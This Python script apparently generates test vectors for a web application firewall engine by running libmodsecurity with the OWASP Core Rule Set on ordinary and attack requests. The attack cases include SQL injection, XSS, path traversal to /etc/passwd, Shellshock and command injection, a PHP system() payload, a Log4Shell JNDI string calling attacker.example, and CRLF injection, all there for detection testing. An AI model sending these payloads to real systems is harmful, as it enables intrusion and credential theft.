# Copyright (C) 2026 Thijs Eilander
# SPDX-License-Identifier: BSD-2-Clause
"""Writes transaction-crs/crs.tv: what libmodsecurity 3.0.19 reports for a few
requests with the pinned CRS at paranoia levels 1 to 4. The format is in
crates/engine/tests/vectors/transaction-crs/FORMAT.

Usage: transaction_crs.py REFERENCE_TOOL CRS_DIRECTORY DIRECTORY
"""
import pathlib
import re
import subprocess
import sys
import tempfile

LEVELS = (1, 2, 3, 4)
SCORES = ["inbound_anomaly_score_pl1", "inbound_anomaly_score_pl2",
          "inbound_anomaly_score_pl3", "inbound_anomaly_score_pl4",
          "blocking_inbound_anomaly_score", "detection_inbound_anomaly_score"]

# The rules of phases 1 and 2 that the engine's loader does not support
# (crates/engine/tests/seclang_crs.rs). All rules of phases 3 to 5 are added.
UNSUPPORTED = {901320, 901340, 905100, 905110, 920480}

HEADERS = [("Host", "example.com"),
           ("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"),
           ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")]
FORM = "application/x-www-form-urlencoded"
BOUNDARY = "----boundary7d1a"
CASES = []


def case(name, kind, uri="/", headers=(), body=None, content=FORM):
    """One request. A header given here replaces the default one of that name."""
    given = {n.lower() for n, _ in headers}
    all_headers = [h for h in HEADERS if h[0].lower() not in given] + list(headers)
    method = "GET"
    if body is not None:
        method = "POST"
        all_headers += [("Content-Type", content), ("Content-Length", str(len(body)))]
    CASES.append((name, kind, method, uri, all_headers, body or ""))


def upload(filename):
    return "\r\n".join([
        f"--{BOUNDARY}",
        f'Content-Disposition: form-data; name="file"; filename="{filename}"',
        "Content-Type: text/plain", "", "hello", f"--{BOUNDARY}--", ""])


case("plain get", "ordinary", "/index.html")
case("query with several arguments", "ordinary",
     "/search?q=blue+shoes&page=2&sort=price&lang=en")
case("cookies", "ordinary", "/account",
     [("Cookie", "session=8f3a9c1e5b7d; theme=dark; lang=en-GB")])
case("form login", "ordinary", "/login", body="username=alice&password=correct+horse+battery")
case("json-like text in a form value", "ordinary", "/settings",
     body="prefs=%7B%22theme%22%3A%22dark%22%2C%22size%22%3A12%7D")
case("long path", "ordinary",
     "/shop/catalogue/garden/furniture/chairs/folding/wooden/2026/summer/items/overview.html")
case("utf-8 value", "ordinary", "/search?city=Z%C3%BCrich&name=Ren%C3%A9e")
case("api call with a token header", "ordinary", "/api/v1/orders/12345",
     [("Accept", "application/json"),
      ("Authorization", "Bearer 4f9d2c7a1b8e4d6f9a3c5e7b2d1f8a6c")])
case("form comment", "ordinary", "/comments",
     body="title=Delivery&text=The+parcel+arrived+on+Tuesday.+Thank+you.")
case("image with a version", "ordinary", "/static/img/logo.png?v=3.2.1",
     [("Accept", "image/avif,image/webp,*/*")])

case("sql injection in the query", "attack", "/item?id=1%27+OR+%271%27%3D%271")
case("sql injection in the form body", "attack", "/login",
     body="username=admin%27+UNION+SELECT+password+FROM+users--+&password=x")
case("sql injection in a cookie", "attack", "/",
     [("Cookie", "id=1+AND+SLEEP(5)--+")])
case("xss in the query", "attack", "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E")
case("xss in a header", "attack", "/",
     [("Referer", "http://example.com/<script>alert(document.cookie)</script>")])
case("path traversal in the path", "attack", "/static/..%2f..%2f..%2fetc%2fpasswd")
case("path traversal in a file name", "attack", "/upload", body=upload("../../../etc/passwd"),
     content=f"multipart/form-data; boundary={BOUNDARY}")
case("command injection in the form body", "attack", "/ping",
     body="host=127.0.0.1%3Bcat+%2Fetc%2Fpasswd")
case("command injection in a header", "attack", "/",
     [("User-Agent", "() { :;}; /bin/bash -c 'id'")])
case("php injection in the query", "attack",
     "/index.php?page=%3C%3Fphp+system(%24_GET%5B%27c%27%5D)%3B+%3F%3E")
case("php file name in an upload", "attack", "/upload", body=upload("shell.php"),
     content=f"multipart/form-data; boundary={BOUNDARY}")
case("java injection in a header", "attack", "/",
     [("X-Api-Version", "${jndi:ldap://attacker.example/a}")])
case("scanner agent", "attack", "/", [("User-Agent", "sqlmap/1.8#stable (https://sqlmap.org)")])
case("bad protocol use: two encodings of length", "attack", "/submit",
     [("Transfer-Encoding", "chunked")], body="a=1")
case("bad protocol use: line break in an argument", "attack",
     "/redirect?to=%0d%0aSet-Cookie:+x=1")


def left_out(crs):
    """The ids that only 3.0.19 can report."""
    ids = set(UNSUPPORTED)
    for path in sorted((crs / "rules").glob("*.conf")):
        text = path.read_text(encoding="utf-8").replace("\\\n", " ")
        for line in text.splitlines():
            if line.lstrip().startswith(("SecRule ", "SecAction ")):
                number = re.search(r"\bid:(\d+)", line)
                if number and re.search(r"\bphase:[345]\b", line):
                    ids.add(int(number.group(1)))
    return ids


def request_line(item):
    _, _, method, uri, headers, body = item
    fields = [method, uri, "1.1", body]
    for pair in headers:
        fields += pair
    return " ".join(f.encode("ascii").hex() or "-" for f in fields)


def run(tool, crs, level):
    """One result per case: (ids, {variable: value}). The rules are loaded once."""
    rules = ["SecRuleEngine DetectionOnly", "SecRequestBodyAccess On",
             f"Include {crs}/crs-setup.conf.example",
             f'SecAction "id:900000,phase:1,pass,nolog,setvar:tx.blocking_paranoia_level={level}"',
             f"Include {crs}/rules/*.conf"]
    with tempfile.TemporaryDirectory() as directory:
        conf = pathlib.Path(directory, "rules.conf")
        conf.write_text("\n".join(rules) + "\n", encoding="utf-8")
        done = subprocess.run([tool, "request", conf], text=True, capture_output=True,
                              input="".join(request_line(c) + "\n" for c in CASES),
                              check=False)
    lines = done.stdout.splitlines()
    if done.returncode or len(lines) != len(CASES):
        sys.exit(f"level {level}: exit {done.returncode}\n{done.stdout}{done.stderr}")
    results = []
    for line in lines:
        ids, scores = line.split(" scores=", 1)
        ids = [] if ids == "ids=-" else sorted(int(i) for i in ids[4:].split(","))
        values = {} if scores == "-" else dict(p.split(":", 1) for p in scores.split(","))
        results.append((ids, values))
    return results


def escape(body):
    return body.replace("\\", "\\\\").replace("\r", "\\r").replace("\n", "\\n")


def main():
    if len(sys.argv) != 4:
        sys.exit("usage: transaction_crs.py REFERENCE_TOOL CRS_DIRECTORY DIRECTORY")
    tool = sys.argv[1]
    crs, directory = pathlib.Path(sys.argv[2]).resolve(), pathlib.Path(sys.argv[3])
    names = [c[0] for c in CASES]
    assert len(set(names)) == len(names), "case names"
    skipped = left_out(crs)
    results = {level: run(tool, crs, level) for level in LEVELS}
    lines = [("# libmodsecurity 3.0.19 with the pinned CRS. Format: FORMAT. "
              "Written by ci/reference/run.sh.")]
    for number, (name, kind, method, uri, headers, body) in enumerate(CASES):
        lines += [f"case {name}", f"kind {kind}", f"request {method} {uri} 1.1"]
        lines += [f"header {n} {v}" for n, v in headers]
        if body:
            lines.append(f"body {escape(body)}")
        for level in LEVELS:
            ids, values = results[level][number]
            # An ordinary request that reports, or an attack that does not, is a
            # mistake in the case.
            if level == 1 and bool(ids) != (kind == "attack"):
                sys.exit(f"{name}: {kind}, but level 1 reports {ids}")
            lines.append(f"level {level}")
            lines.append(" ".join(["ids"] + [str(i) for i in ids if i not in skipped]))
            only = [str(i) for i in ids if i in skipped]
            if only:
                lines.append(" ".join(["skipped"] + only))
            lines += [f"is {v} [{values[v]}]" if v in values else f"no {v}" for v in SCORES]
    directory.mkdir(parents=True, exist_ok=True)
    (directory / "crs.tv").write_text("\n".join(lines) + "\n", encoding="ascii")
    print(f"{len(CASES)} CRS transaction cases, levels 1 to 4")


main()
